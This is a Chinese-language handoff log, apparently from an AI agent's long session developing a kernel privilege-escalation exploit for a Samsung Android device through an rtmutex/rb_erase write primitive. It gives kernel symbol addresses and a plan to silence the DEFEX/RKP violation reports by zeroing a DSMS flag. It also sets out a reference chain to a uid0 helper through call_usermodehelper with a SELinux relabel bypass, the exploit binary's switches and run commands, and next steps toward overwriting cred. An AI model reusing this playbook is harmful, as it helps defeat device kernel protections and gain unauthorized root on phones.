可写目标  ⇒ 写入成功 ⇒ 链继续执行 ⇒ 后续崩在 rb_insert_color_cached / adjust_prio_chain

⇒ **`rb_insert_color_cached+0x44` / `rt_mutex_adjust_prio_chain+0x35c` 这类崩溃
   恰恰是"写入成功、链继续"的证据**
⇒ 真正的问题不是"写入是否成功"，而是 **"写入成功后如何让链体面退出"**
```

### 20.3 ★★★ defex→RKP 报告链的单点切断目标
```asm
dsms_send_message:   bl   dsms_is_initialized
                     cbz  w0, <跳走>            ; 未初始化 ⇒ 不发送！
dsms_is_initialized: adrp x8, 0xffffff800b4a9000
                     ldrb w0, [x8, #3008]       ; 3008 = 0xBC0
                     ret
```
```
⇒ **is_dsms_initialized_flag = 0xffffff800b4a9bc0**（可写 .bss）
⇒ 写 0 ⇒ defex 的违规报告发不出去 ⇒ netlink 不被调用 ⇒ RKP 不 panic
⇒ 这是绕开"改 cred 必 panic"的唯一已知手段
```

### 20.4 可写区边界（实测）
```
❌ 只读：0xa32c620(ashmem_misc.fops)、0xa4d0fc0(defex 开关)、
         0xa4e5200(selinux_enforcing)、0xa4e50d8(init_cred)
✅ 可写：slab 对象、.bss 段 0xb363000+（6723 个符号，其中 81 个安全相关）
```

### 20.5 写原语的安全值域
```
parent = pc & ~3 ⇒ 只有 pc ∈ {0,1,2,3} 走 parent==0 的安全分支
pc=0 写 0；pc=1 写 1；pc=2 写 2；pc=3 写 3
```

### 20.6 链是概率性的
```
本会话约 3/8 到达 rb_erase_cached；失败崩点每次都不同
（rt_mutex_adjust_prio_chain+0x35c / rb_insert_color_cached+0x44 / rb_erase_cached+0x20）
uptime 不是因素（up=225 成功、up=100/216 失败）
⇒ 需要多次重试，每次失败约 2 分钟恢复
```

### 20.7 下一会话的三条路线（按可行性）
```
【路线 1】让链在写入后安全退出
  · 在 run_stage 里加 stage_cleanup（g_probe 路径目前没有）
  · 或调整 trigger 让 requeue 为 false（rtmutex.c 613 行 `if (!requeue)` 分支）
  · 或让 H_B 的 waiter 在写完后立刻从树里摘除
  ⇒ 解决后：第 1 次写 dsms=0（不崩）→ 第 2 次改 cred → 判据 B

【路线 2】找跨重启持久的写入目标
  · .bss 变量重启即复位 ⇒ 不行
  · 除非能写文件系统（需先有 root，循环依赖）

【路线 3】利用开机早期窗口
  · 假设 DSMS daemon 启动前 is_dsms_initialized_flag == 0
  · 若成立 ⇒ 开机后立刻改 cred，报告自动被吞 ⇒ 单次成功
  · **本轮测试因 KP 过期未判定，值得重试**
  · 测试：低 uptime（<70）时跑 G12_RIGHT_FROM_CUR=0x7f8 G12_PC_ABS=0
```

### 20.8 真实利用链参考（CKAndroidProject/ghostlock）
```
rb_erase → 覆写 ashmem_misc.fops → KernelSnitch(tracefs) 泄漏
→ pipe physrw → fake workqueue → call_usermodehelper → uid0 helper
DEFEX 绕过：helper bind-mount 到 /system/bin/bc + chcon u:object_r:system_file:s0

本机不适用 ashmem 分支（ashmem_misc.fops 实测只读）
但 call_usermodehelper / system_unbound_wq / anon_pipe_buf_ops 本机都有：
  call_usermodehelper_exec_work = 0xffffff80080d84f4
  system_unbound_wq             = 0xffffff800ac1e708
  anon_pipe_buf_ops             = 0xffffff8009a22900
  kmalloc_caches                = 0xffffff800a4cf2f8
```

### 20.9 工程纪律（本会话踩过的坑）
```
1. 构建后必须 `grep error`，不能只看 tail —— 曾因 `2>&1|tail -2` 掩盖 error，
   多轮测试跑的是旧二进制
2. 崩溃后必须核对 KP 时间戳 vs 跑前 uptime —— 多次抓到旧 KP 导致误判
3. 泄漏 current 后校验 (g_cur & 0xfff) != 0
4. 每次开机最好只跑一次 exploit
```

## 二十一、★★★ 最重要的一条纠正：判据 A 需要重新评估

### 旧认识（错误，本会话用了 130+ 轮基于它推理）
```
「KP 里出现 `pc : rb_erase_cached+0x188/0x3f8` + 指定靶地址」
  ⇒ 认为判据 A（写原语）达成
```

### 新证据（本会话 2515–2520 轮，三次独立验证）
```
用 `task->comm`（TASK_COMM = 0x8b8，已由 __set_task_comm 与 __get_task_comm
两个函数交叉确认）作为**可读回**的自证靶标：

| 配置 | comm 是否被写 |
|------|--------------|
| PITREE + FLOOD | ❌ 未写 |
| FLOOD（无 PITREE） | ❌ 未写 |
| 无 PITREE 无 FLOOD（判据 A 同款） | ❌ 未写 |
| pc=3（安全分支可辨认值，写 3 ⇒ comm≠glf） | ❌ 未写 |
| G12_FLOOD=RIGHT（整片填靶地址） | ❌ 未写 |
⇒ **5 种配置全部未写入**
```

### 为什么矛盾（关键解释）
```
「到达 rb_erase_cached+0x188」只证明 **CPU 执行到了那条 str 指令**：
  · 靶是**只读**地址（0xa32c620 / 0xa4d0fc0）⇒ str 随即 page fault
    ⇒ 链终止 ⇒ KP 干净可读（这就是判据 A 原始证据的来源）
  · 靶是**可写**地址（comm）⇒ 无 fault ⇒ 但 comm 未变
    ⇒ 说明 str 根本没执行，或执行的写不是 `right`
⇒ **判据 A 的证据强度必须降级：写原语尚未真正建立**
```

### 下一会话的两条路
```
【路 1】统计成功率（不需要新代码）
  同一配置连跑 10+ 次，每次读 /proc/*/comm 判断是否被写
  · 偶发成功 ⇒ 概率问题（页回收时序），需提高命中率
  · 从不成功 ⇒ 该配置根本不写，需换 trigger 拓扑

【路 2】构建机（<build-host>）恢复后用 QEMU+gdb
  · 在 rt_mutex_adjust_prio_chain 入口读
    task->pi_waiters.rb_leftmost 与 orig_waiter 是否相等
  · 在 rb_erase_cached 前下断点，确认是否真的进入
  ⇒ 这是唯一能看清 chain 的手段
```

## 二十二、本会话（2353–2520）已确认的改进（这些是真实的）

| # | 改进 | 验证方式 |
|---|------|---------|
| ① | 运行模式 `mid2`（单写）→ `root`（g_probe=28，r2+r3 多写） | mi10 参考实现是三写法 |
| ② | `g_task` 必须 = `init_task`（用 `g_cur` 会让 `wake_up_process` 锁自持的 `pi_lock`） | mi10 gl12.c 原文注释 |
| ③ | `G12_PITREE=1`：`rb_erase` 擦的是 `pi_tree`(waiter+0x18) 不是 `tree_entry`(waiter+0x00) | 本项目 ★2205 注释 |
| ④ | `current` 泄漏必须做段校验 `(v>>36)==0xffffffc` | 日志验证：从 .data `0xffffff80...` 纠正到 slab `0xffffffc0...` |
| ⑤ | **成功路径不能调用 `stage_cleanup`** | mi10 原文「No stage_cleanup on the success path」；修后设备不再崩，trigger 能跑到 `post-go`/`r2-done` |
| ⑥ | `SOFF` 必须 `0x80`（曾误改 `0x78`） | KP：`0x78` 时 prio(111=0x6f) 落进 `waiter->lock` ⇒ `_raw_spin_trylock` 拿到 `0x6f` 崩 |
| ⑦ | `TASK_COMM = 0x8b8` | `__set_task_comm` 与 `__get_task_comm` 双函数确认 |
| ⑧ | 写原语只能安全写「指针字段」 | 写 int 标量（`perf_event_paranoid`）⇒ 被当 rb_node 解引用 ⇒ `_raw_spin_trylock` 拿垃圾指针崩 |

## 二十三、工程纪律（本会话踩过的坑，务必遵守）

```
1. 构建后必须 `grep error`（`2>&1|tail -2` 曾掩盖 gcc error，多轮跑旧二进制）
2. push 后必须核对 md5（曾出现同大小但内容不同；push 偶发 `error: closed` 需重试）
3. 崩溃后必须核对 KP 时间戳/PID 与跑前 uptime（多次抓到旧 KP）
4. 泄漏 current 后校验 `(v>>36)==0xffffffc && (v & 0xfff)!=0`
5. **跑 + 读必须写在同一条 adb shell 命令里**（设备会在 3-10 秒内崩溃）
6. 每次必须显式 `-s <device>:5555`；`adb devices` 里有 127.0.0.1:5555 /
   127.0.0.1:6666 / emulator-5554 三个**非目标**设备，绝不触碰
7. 设备重启后需等 uptime > 90 再跑；adbd 常需多次 `adb connect` 才恢复
```

# ===== 本会话（2353–2646 轮，约 295 轮）最终结论 =====

## 一句话状态
**判据 A 未达成、判据 B 未达成。设备端参数空间已穷尽，唯一出路是回 QEMU
标定 `WAITER_DEPTH` 常量（target_c1q.h 自承"暂借 alioth 值，待 perf 标定"）。**

## 已完成（勿重做）
| # | 结论 | 证据 |
|---|------|------|
| A117 | 触发率低是测量误差，必须 `IP_ADD_MEMBERSHIP` | 1/13 → 1/1 |
| A118 | 写地址 = `root` = `lock + 0x08` | 反汇编 |
| A119 | lock 完全受控（毒 lock 精确命中） | `x0 = 0xdead0000` |
| A120 | M2 不可删（-35 → -3） | KP |
| A121 | `W_RIGHT`=0x88 与 `ss_family` 冲突 | `stamp offsets` 打印 |
| A122 | adjtimex 通道不可用 | `_raw_spin_trylock+0x1c` |
| A123 | **`x0` 恒 =0x80 = soff ⇒ 链读栈帧不在 stamp 落点** | 多轮 KP |
| A124 | 工程纪律三条（pgrep / pkill qemu / push 前验字符串） | — |

## 设备端已穷尽的证据
```
G12_SOFF: 0x80 → 能跑（但 W_RIGHT 被覆盖）
          0x40 → -99
          0x78 → rc=0, o.txt 0 行（静默早退）
          0x90 → rc=0, o.txt 0 行
对齐靶   : 0x...0002 → rc=0, 0 行（与 8 字节对齐约束数学互斥）
```

## 下一会话第一步（唯一）
```
1. 给 QEMU 的 mid2 路径所有 waitv 加 10s 超时 + 打印 "STUCK@<name>" 并 _exit(9)
   ⇒ 解决 §二四九 的 "falling back to init_stack page 之后挂住"
2. QEMU 跑通后，在 rt_mutex_adjust_prio_chain 入口打印
     p->pi_blocked_on  与  task->stack
   ⇒ 差值 = 真实 WAITER_DEPTH
3. 写进 target_c1q.h，重算 g_soff_base
4. 设备跑一次 ⇒ KP 的 x9/fault == 靶 ⇒ 判据 A
5. 换可写靶（selinux_ss / cred）⇒ 判据 B
```

## 设备侧现状
```
glf: /data/local/tmp/glf  md5 7780b8bfd098341b3384415de39eda87（= 当前源码构建，已验证）
含开关：G12_STAMP_SM / G12_SM_MARKS / G12_SM_SLOT / G12_SM_VAL /
        G12_FLOCK / G12_FLOCK_SB / G12_FILL_MANY / G12_DUMP_BUF /
        G12_STAMP_ADJ / G12_MIN_TOPOLOGY / G12_NO_M2 / G12_NO_V6
基线命令：
  G12_RIGHT_ABS=0xffffff800a32c620 G12_PC_ABS=0 G12_WPRIO=0 \
  G12_TASK_FROM_CUR=1 G12_DO_CLEANUP=1 G12_NO_V6=1 ./glf mid2
```

# ===== 第 1000 轮（最终）交接：状态与精确下一步 =====

## 一句话状态
判据 A/B **均未达成**。但已把问题从"触发不可控、落点不明"推进到：
**触发 1/1、waiter 落点精确标定（buf+0x40 == waiter->lock）、全字段可写**；
当前卡点 = `rt_mutex_adjust_prio_chain` 在 **erase 之前**就返回。

## 已确证的硬数据（附证据位置）
```
A117 IP_ADD_MEMBERSHIP 修复 ⇒ 触发 1/13 → 1/1
A127 waiter->task 被当 task_struct* 用（fault = dead0000000008c8 = p+pi_lock@0x8c8）
A131 pselect(320) 的 fd_set 落到 waiter 上（fill 值出现在 x0，pc=_raw_spin_trylock）
A132 buf+0x40 == waiter->lock（每槽编码 0xdead…|off，x0=dead…0040）
A133 QEMU: core_sys_select 的 stack_fds = 栈基+0x3cc8；设备 node = 栈基+0x3ce0
A134 假锁 root→只读靶 仍无崩溃 ⇒ erase 未执行；owner/task/leftmost 四种组合均无崩溃
```

## 设备可用开关（glf，均验证同源）
```
触发/基础：G12_RIGHT_ABS / G12_PC_ABS / G12_WPRIO / G12_TASK_FROM_CUR / G12_DO_CLEANUP / G12_NO_V6
pselect ：G12_STAMP_PS / G12_PS_N / G12_PS_FILL / G12_PS_MARK / G12_PS_WAITER / G12_PS_SELF /
           G12_PS_ATOFF / G12_PS_ATVAL / G12_BUF_OFF
waiter  ：G12_W_PC / G12_W_RIGHT / G12_W_LEFT / G12_W_TASK / G12_W_LOCK / G12_W_PRIO /
           G12_W_OWNER / G12_W_OWNER_CUR / G12_W_ROOT / G12_W_LEFTMOST
其它    ：G12_POISON_MANY / G12_POISON3 / G12_TASK_SET / G12_OWNER_SET / G12_SM_MARKS / G12_SM_SLOT
```

## 下一步（唯一路径：QEMU 断链，同版本 4.19.113）
```
1. 把 gl12g（含 pselect 与 H_B 触发）放进 initrd；先用已建好的 initrd_psl.cpio.gz 验证断点通路
2. 在 rt_mutex_adjust_prio_chain 入口与 return 处各下一个断点，打印：
     x0(task) / x1(requeue) / x2(orig_lock) / x4(orig_waiter)
     lock->owner / lock->waiters.rb_node / lock->waiters.rb_leftmost
     task->pi_waiters.rb_leftmost
   并在返回后打印 ret（判断走了哪个 EDEADLK / requeue 分支）
3. 对照 kernel/locking/rtmutex.c（QEMU 侧源码在 /root/glqemu/linux-4.19.113/）
   定位链在 erase 前返回的那一行（大致 600–640 行区间）
4. 据此调 waiter 字段（prio 110 / parent_color / pi_tree 三个字段）直到命中
   rtmutex.c:665 的 rt_mutex_dequeue ⇒ 判据 A
5. 判据 A 达成后 → 把 root/靶换成 cred 相关地址 ⇒ 判据 B
```

## 判据 A 的最短可行路径提示
```
QEMU 已实测：core_sys_select 的 fd_set 在 栈基+0x3cc8，与设备 waiter(栈基+0x3ce0) 仅差 0x10
⇒ QEMU 里可以直接用"扫描 buf 偏移"的方式找到让 orig_waiter == top_waiter 的字段组合，
   不必再在设备上盲扫
```

## 交付与仓库
```
https://github.com/moepr/ghostlock-n981u   (public; main)
本机文件：
  tmp/root/PROJECT_STATE.md      研究日志（每步原始输出）
  tmp/root/DO_NOT_REDERIVE.md    A1–A134 防重复清单
  tmp/root/NEXT_SESSION.md       本文档
  tmp/root/target_c1q_419.h      本机符号/结构偏移（kernel.bin + relocs.txt 验证）
  tmp/root/qemukit_rebuild/      源码与 gdb 脚本
QEMU 侧（构建机:/root/glqemu/）：Image.fidelity / vmlinux.fidelity / initrd_psl.cpio.gz /
  probe.py / psrun.sh / walk.py / walkrun.sh
```
